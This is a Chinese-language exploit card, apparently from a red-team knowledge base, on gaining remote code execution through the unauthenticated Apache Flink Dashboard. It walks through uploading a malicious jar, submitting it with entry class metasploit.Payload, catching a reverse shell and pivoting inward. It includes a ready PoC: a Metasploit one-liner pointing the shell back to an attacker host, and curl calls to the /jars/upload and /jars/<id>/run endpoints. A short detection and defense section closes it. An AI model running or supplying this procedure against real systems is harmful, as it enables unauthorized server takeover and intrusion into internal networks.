---
id: web-java-component-flink-dashboard-unauth-jar-upload-rce
title: Apache Flink Dashboard 未授权 Jar 上传与任务提交 RCE：Add New 上传恶意 jar 后 Submit 以 flink 用户执行
type: scenario
domain: web
path: web/java/component
technique: flink-dashboard-unauth-jar-upload-job-submit-rce
tags:
- java
- flink
- dashboard
- jar-upload
- rce
- unauth
- big-data
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-17'
verification:
  verified_by: verifier-V881
  verified_at: '2026-11-17T00:57:13+08:00'
  notes: 已对照原文 06-07 图核对 Apache Flink Dashboard Version 1.11.2、Add New 上传 java0ne.jar（entry class metasploit.Payload）→Submit、上线后 uid=9999(flink)、docker 内网 172.18.0.2；与既有 flink-streaming-platform-web 第三方管理端卡边界成立（自带 Dashboard/REST vs 拼接 flink run）；REST 端点 /jars/upload、/jars/<id>/run 与 msf 模块名为卡片按通用 API 补充（原文未给完整请求，卡内已注明）；原文未给版本区间未设 versions；PoC 未实跑。
url: /docs/web/java/component/web-java-component-flink-dashboard-unauth-jar-upload-rce/
draft: false
kb_aliases:
- Flink 未授权上传 jar
- Flink Dashboard RCE
- Submit New Job
- jars/upload
- metasploit.Payload
- Apache Flink 1.11
---

## 一句话结论

Apache Flink 的 JobManager Dashboard 默认常无认证，攻击者可在「Submit New Job」中上传任意 jar 并提交任务；jar 的入口类会在 Flink 集群内以 flink 服务账户执行，配合 msf 生成的 `metasploit.Payload` 等入口类即可直接获得服务器 shell（本例 Flink 1.11.2 vulhub 容器内为 uid=9999(flink)）。

## 原理

- **Flink REST API**：JobManager 默认在 8081 端口提供 REST API，`/jars/upload` 接收 jar 上传并返回 jar id，`/jars/<id>/run` 用指定 `entryClass` 与参数提交作业；Dashboard 的「Submit New Job → Add New → Submit」就是这两个接口的封装。
- **默认无认证**：开源 Flink 默认不启用认证/授权，内网或暴露到公网的 Dashboard 可被任意访问；文章扫描到 `http://192.168.1.17/#/overview` 的 Dashboard 即为可直接操作。
- **jar 入口类在集群执行**：上传的 jar 被提交为作业后，Flink 在 JobManager/TaskManager 进程中加载并执行其入口类的 `main()`；作业代码拥有 flink 服务账户权限，可直接执行系统命令/反弹 shell。
- **为什么用 msf jar**：Metasploit 的 Flink 模块生成的 jar 以 `metasploit.Payload` 为入口类，上传并提交后由 Flink 加载执行其中的 payload，从而回连攻击者监听器；本例上线后 `id` 为 `uid=9999(flink)`，`ifconfig` 显示 docker 内网 172.18.0.2。
- **利用面**：内网扫描发现 Flink Dashboard（默认 8081/HTTP，页面标题 Apache Flink Dashboard）后，先看 Overview 的 Version/Commit 确认版本，再上传 jar；无需任何数据库/账号凭据。

## 触发条件

- 目标 Flink JobManager REST/Dashboard 可从攻击者网络访问（默认 8081），且未启用认证或反向代理访问控制。
- 攻击者能上传 jar 并提交作业（Dashboard 或 REST API），目标可回连攻击者监听端口。
- 目标集群允许执行用户提交的作业（默认允许），flink 账户有执行命令的权限。

## 利用步骤

1. 扫描/访问 Flink Dashboard（`http://host:8081/#/overview`），记录 Version/Commit 与运行模式。
2. 生成恶意 jar：用 Metasploit 的 `exploit/multi/http/apache_flink_unauth_upload_exec`（或手工构造入口类执行命令的 jar）。
3. 在 Dashboard 的「Submit New Job」点击「Add New」上传 jar，或直接调用 `POST /jars/upload` 上传。
4. 提交作业：Entry Class 填 `metasploit.Payload`（或自定义入口类），点击「Submit」，或调用 `POST /jars/<jarid>/run` 指定 `entryClass`/`programArgs`/`parallelism`。
5. 在攻击端监听，接收反连 shell；执行 `id`、`ifconfig` 确认权限与网段（本例 flink 用户、docker 内网）。
6. 以该容器/主机为跳板继续内网探测；记录 Dashboard URL、上传 jar 名、entry class 与作业 id 作为证据。

## PoC

```bash
# Metasploit 模块（自动化上传+提交）
msfconsole -q -x "use exploit/multi/http/apache_flink_unauth_upload_exec; \
set RHOSTS target; set RPORT 8081; set LHOST attacker; set LPORT 4444; run"

# 或手工 REST 调用（jar id 以 upload 返回为准）
curl -s -F "jarfile=@payload.jar" http://target:8081/jars/upload
curl -s -X POST http://target:8081/jars/<jarid>/run \
  -H "Content-Type: application/json" \
  -d '{"entryClass":"metasploit.Payload","programArgs":"","parallelism":1}'
```

## 变体与关联

- 变体：若 REST 需要认证但 Dashboard 未受保护，可走 UI；反之亦然；也可利用 Flink SQL Client/`flink run` 提交任意作业（需 CLI 访问）。
- 变体：作业入口类可执行任意 Java 代码（Runtime.exec/ProcessBuilder/反射加载），不一定依赖 msf jar；也可在 TaskManager 上执行以扩大影响。
- 关联：[[web-java-component-nacos-derby-removal-sqlj-install-jar-rce]]（Java 组件 jar/类加载 RCE 的同类思路）、[[web-java-component-tomcat-invoker-servlet-axisadmin-aar-upload-rce]]（上传部署包 getshell）、[[web-java-component-weaver-ecology-bshservlet-invoker-rce]]（同次红队中另一台 Java 组件的命令执行入口）。
- 边界：Flink 启用认证/授权、Dashboard 仅监听内网/回环、作业提交需签名或白名单、flink 进程无出网权限时链断；文章未给出完整 HTTP 请求，REST 细节按 Flink 通用 API 补充，需按目标版本验证。

## 检测与防御

- 检测：Flink Dashboard/REST 的 `/jars/upload`、`/jars/*/run` 访问与异常 jar 上传；JobManager 日志出现未知 entry class 与作业提交；flink 进程创建 `bash`/`nc` 等子进程或外联。
- 防御：Flink Dashboard/REST 只监听内网/回环并用反向代理加认证；升级到支持并启用安全认证的版本；以低权限账户运行 Flink；对作业 jar 做签名/白名单；限制 flink 出站访问。
